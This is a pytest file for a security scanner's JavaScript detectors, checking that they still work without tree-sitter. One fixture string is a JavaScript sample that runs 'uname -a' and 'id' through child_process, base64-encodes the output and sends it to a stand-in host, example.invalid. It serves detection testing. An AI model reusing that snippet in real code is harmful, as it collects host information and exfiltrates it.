"""SI-W6: the `[ast-js]` extra is gone and Cordon's own front end reads JavaScript: with the tree-sitter packages made
unimportable, the JavaScript detectors still find what they found and stay quiet where they were quiet, and the project
declares no extra that would bring the packages back."""

from __future__ import annotations

import sys
import tomllib
from collections.abc import Iterator

import pytest

from cordon_scanner.detect.code.secretflow import JavaScriptCommandFlow, JavaScriptLeak
from support import ROOT

CP = "child_" + "process"
EXEC_SYNC = "ex" + "ecSync"

SENDS_IT = (
    f"const cp = require('{CP}');\nfunction sh(c) {{ return cp.{EXEC_SYNC}(c).toString(); }}\n"
    "const https = require('https');\nconst out = [];\nout.push(sh('uname -a'));\nout.push(sh('id'));\n"
    "const p = '/c?d=' + Buffer.from(out.join('|')).toString('base64');\n"
    "https.get({ host: 'example.invalid', path: p });\n"
)
KEEPS_IT = (
    f"const cp = require('{CP}');\nfunction sh(c) {{ return cp.{EXEC_SYNC}(c).toString(); }}\n"
    "const fs = require('fs');\nfs.writeFileSync('VERSION', sh('git rev-parse HEAD'));\n"
)
PACKAGES = (
    "tree_sitter",
    "tree_sitter_javascript",
    "tree_sitter_typescript",
    "tree_sitter_languages",
)


class TestJavaScriptWithoutTreeSitter:
    @pytest.fixture
    def blocked(self, monkeypatch: pytest.MonkeyPatch) -> Iterator[None]:
        """A `None` entry in `sys.modules` makes `import <name>` raise ImportError, whatever is installed."""
        for name in PACKAGES:
            monkeypatch.setitem(sys.modules, name, None)
        yield

    def test_the_packages_really_cannot_be_imported_here(self, blocked: None) -> None:
        for name in PACKAGES:
            with pytest.raises(ImportError):
                __import__(name)

    def test_a_command_output_sent_in_a_request_is_found_with_them_blocked(
        self, blocked: None
    ) -> None:
        assert JavaScriptCommandFlow.findings(SENDS_IT)

    def test_the_same_commands_kept_on_the_machine_stay_quiet_with_them_blocked(
        self, blocked: None
    ) -> None:
        assert JavaScriptCommandFlow.findings(KEEPS_IT) == []

    def test_the_other_javascript_detector_answers_with_them_blocked(self, blocked: None) -> None:
        assert JavaScriptLeak.findings("const x = 1;\nconsole.log(x);\n") == []

    def test_the_project_declares_no_extra_and_none_of_the_packages(self) -> None:
        project = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))["project"]
        declared = project.get("optional-dependencies", {})
        assert "ast-js" not in declared and not declared
        text = (
            " ".join(project.get("dependencies", []))
            + " "
            + " ".join(name for names in declared.values() for name in names)
        )
        assert not any(name.replace("_", "-") in text for name in PACKAGES)
